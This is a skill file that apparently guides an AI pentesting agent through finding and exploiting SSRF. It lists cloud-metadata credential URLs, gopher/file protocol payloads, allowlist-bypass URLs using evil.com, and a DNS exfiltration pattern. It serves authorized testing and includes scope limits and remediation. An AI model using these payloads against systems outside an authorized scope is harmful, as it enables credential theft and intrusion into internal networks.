---
name: ssrf-hunter
description: Use this skill when identifying, confirming, and exploiting Server-Side Request Forgery (SSRF) in web applications, including blind SSRF, allowlist/validation bypasses, and cloud metadata extraction.
---

# SSRF Hunter (Server-Side Request Forgery)

Find and exploit SSRF: the server is tricked into issuing requests to attacker-chosen destinations. The defensive model (OWASP SSRF Prevention Cheat Sheet) is inverted here: **every protection documented there is a bypass target**. Confirm everything out-of-band; never report an unconfirmed suspicion.

## Boundaries

- Stay within the task's defined scope (hosts, ports, rate limits). Internal network targets reached *through* the SSRF must still be justified by the engagement scope — pivot carefully, document every internal hop.
- Cloud metadata theft is high-severity but destructive-adjacent: retrieve only what proves access (e.g. list the IAM role name), do not exfiltrate bulk credentials beyond the minimum evidence.

## Phase 1 — Surface discovery

Anywhere the server fetches a URL or host from user-controlled input is a candidate. Record each with `record_fact`.

**High-value sinks** (from the cheat sheet's context section — these are the features defenders are told to protect):

| Feature class | Example input vectors |
|---|---|
| Remote media fetch | avatar/image URL, "import from URL", URL preview/unfurl, favicon fetch |
| Server-side rendering | HTML→PDF, headless-browser screenshots, video/image conversion (engines fetch URLs embedded in the *document*, not just parameters) |
| Webhooks / callbacks | user-configured webhook URL, OAuth `redirect_uri`/`request_uri`, pingback/trackback |
| Proxy-ish endpoints | `url=`, `uri=`, `dest=`, `target=`, `feed=`, `host=`, `site=`, `callback=`, `next=`, `data=` |
| Structured doc parsers | XML (XXE→SSRF), SVG upload, PDF with remote refs, DOCX/XLSX external entities, RSS/Atom import |
| API specs | server-side OpenAPI/GraphQL introspection fetch, "test connection" features for user-supplied DB/API endpoints |

Discovery methods: grep frontend bundles (`api-recon` output) for URL-shaped parameters; watch runtime traffic for requests whose *body contains a URL*; check `Referer`-driven fetches and webhook config UIs.

## Phase 2 — Detection (OOB first)

SSRF confirmation is almost always **out-of-band**; inline responses are usually absent or generic.

1. Mint a unique token per candidate: `oast_token()` → e.g. `<token>.oast.example`.
2. Submit `http://<token>.oast.example/` through the candidate input.
3. `oast_poll()` after the app's fetch latency (webhook/async features can take minutes — poll with backoff, note the delay).
4. **A DNS-only hit still counts as confirmed SSRF** (the server resolved your host); a full HTTP hit tells you the egress stack (User-Agent reveals curl/Java/Go/headless Chrome → later protocol/bypass choices).

Per-parameter tokens: encode the parameter name in the OAST subdomain so one poll maps hits back to the vulnerable field.

`record_fact` each confirmed callback with the token, source parameter, and observed User-Agent/IPs.

## Phase 3 — Impact escalation

Once a fetch is confirmed, enumerate what the server can reach. Work this table top to bottom; stop when impact is proven.

### 3.1 Cloud metadata (highest value, try first)

| Provider | URL | Notes |
|---|---|---|
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/` | then `iam/security-credentials/` → role name → creds |
| AWS ECS task creds | `http://169.254.170.2/v2/credentials` | needs relative URI from `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`; try the fixed path |
| AWS EKS pod identity | `http://169.254.170.23/v1/credentials` | |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | requires header `Metadata-Flavor: Google` — only works if you control headers; try `http://169.254.169.254/` variant which may answer without it |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | requires `Metadata: true` header |
| IMDSv2 | needs `PUT` with `X-aws-ec2-metadata-token-ttl-seconds` first | SSRF via GET/POST bodies usually cannot do the PUT — **state IMDSv2 as a mitigation in the report**, move on |

### 3.2 Internal network

- Loopback variants: `127.0.0.1`, `127.1`, `0.0.0.0`, `[::1]`, `0`, and the service's own port via `http://127.0.0.1:<port>/`.
- Private ranges: `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`; IPv6 `fc00::/7`, `fe80::/10`.
- Port-scan via response deltas (timing, error text, status) if responses differ, or via OAST-less connect attempts if the app exposes fetch success/failure. Common: 80/443/8080/8443 (HTTP), 6379 (Redis), 9200 (ES), 5432/3306 (DB banners via gopher/dict), 2375 (Docker), 8086 (InfluxDB), 9000 (various admin).
- Kubernetes: `https://kubernetes.default.svc/`, `http://169.254.169.254` equivalents on the cloud.

### 3.3 Protocol smuggling

SSRF is not HTTP-only. Once the sink is confirmed, probe schemes:

| Scheme | Use |
|---|---|
| `file://` | local file read (`file:///etc/passwd`, `file:///proc/self/environ`) |
| `gopher://` | raw TCP → Redis (`_INFO`, `_SET`), memcached, SMTP, MySQL |
| `dict://` | service banners, memcached stats |
| `phar://` (PHP) | unserialize gadget chains when combined with file write |
| `ftp://`, `sftp://`, `tftp://`, `ldap://` | per-stack support |

Scheme support depends on the fetching library (curl supports nearly all; Java `HttpURLConnection` very few). The User-Agent/IP from Phase 2 tells you which.

## Phase 4 — Bypassing the defenses (the cheat sheet's own controls)

Each control below is quoted from the OWASP prevention guidance; test the corresponding bypass **in order of effort**.

### 4.1 Allowlist / input-validation bypasses

Defenders are told to validate IP/domain/URL against an allowlist. Attack the validation:

1. **Parser confusion** (highest yield — the cheat sheet itself flags it): different URL parsers extract different hosts from the same string. The validation layer and the fetcher are often different parsers.
   - `http://allowed.com\@evil.com` — WHATWG treats `\` as path separator (host `allowed.com`), Python `urllib.parse` treats everything before the last `@` as userinfo (host `evil.com`).
   - `http://evil.com#@allowed.com`, `http://allowed.com#@evil.com`, `http://allowed.com@evil.com/`, `http://evil.com?.allowed.com`.
   - Test against *both* the block direction and the allow direction.
2. **Alternative IP encodings** (the cheat sheet names these exact classes — Hex, Octal, Dword, URL, Mixed):
   - `169.254.169.254` ≡ `0xa9fea9fe` (hex) ≡ `0251.0376.0251.0376` (octal) ≡ `2852039166` (dword) ≡ `169.254.43518` (partial dword) ≡ `%31%36%39.254.169.254` (URL-encoded).
   - IPv6 and IPv4-mapped: `http://[::ffff:169.254.169.254]/`, NAT64 `http://[64:ff9b::a9fe:a9fe]/` — explicitly called out in the deny-list section as slipping past IPv4-shaped checks.
3. **Redirect bypass**: validation checks the submitted URL, but the fetcher follows redirects. Host an endpoint returning `302 Location: http://169.254.169.254/...` (OAST HTTP service or any controlled host). The cheat sheet tells defenders to *disable redirect following* — so test whether they did. Also try protocol-upgrade redirects (`302 → gopher://` / `file://`) against curl-based fetchers.
4. **DNS rebinding / TOCTOU**: validation resolves the domain and approves a public IP; the fetcher re-resolves and gets an internal one. Point your domain at two A records (public + `169.254.169.254`) or use a rebinding service with TTL 0. The cheat sheet now tells defenders to pin the validated IP at connection time — check whether the race still exists.
5. **Suffix/substring matching**: `allowed.com.evil.com`, `evilallowed.com` — defenders are told to use exact comparison after lowercase normalization; many don't.
6. **Deny-list gaps**: if only deny-listing is in place (Case 2 in the cheat sheet), the block table itself is your target list — try every range in 3.1/3.2 plus the encodings in (2). Decimal/dword of `127.0.0.1` = `2130706433` is a classic miss.

### 4.2 Webhook-token defense (Case 2)

Defenders may require a secret token in the callback. This defeats *unauthenticated* abuse but not an attacker who can register their own webhook — capture the outbound token from your own OAST HTTP request and note it as a design limitation, not a blocker.

### 4.3 Network-layer egress filtering

If direct internal IPs time out but external fetches work: egress firewall. Bypasses: rebinding (firewall sees public IP), redirect through your allowed external host, IPv6 if only IPv4 egress is filtered, and DNS exfiltration (`http://$(data).token.oast.example` often survives full HTTP egress blocks).

## Phase 5 — Blind SSRF & proof

- Blind (no response reflected): proof = OAST interaction + a *differential* behavior (timing/error when port open vs closed, or internal-only hostname resolving). One DNS hit + nothing else = low-severity finding unless escalated.
- Response-reflecting: fetch `file:///etc/hostname` or the metadata endpoint and show the content inline — strongest evidence.
- Screenshot/keep the full request, the callback log, and any reflected content.

## Reporting

`report_finding` per **confirmed** instance with:

- Vulnerable parameter/endpoint and the exact request.
- OAST evidence (token, timestamps, resolver IP, User-Agent) via `traffic_refs` where captured.
- Impact ceiling demonstrated: metadata access (which provider, which path), internal hosts/ports enumerated, files read, or protocol smuggling achieved.
- Bypass class used (parser confusion / encoding / redirect / rebinding / deny-list gap) — this maps 1:1 to the OWASP remediation the dev team must apply.
- Remediation pointers from the cheat sheet: allowlist over deny-list; disable redirect following; validate resolved IP at connect time (no second DNS lookup); reject parser-disagreeing URLs; normalize IPv4-mapped/NAT64 before range checks; IMDSv2 where applicable.

**Never** report from a scanner hit or a suspicion without an OAST callback or reflected content — unconfirmed candidates go to `record_fact(confidence="inferred")`.
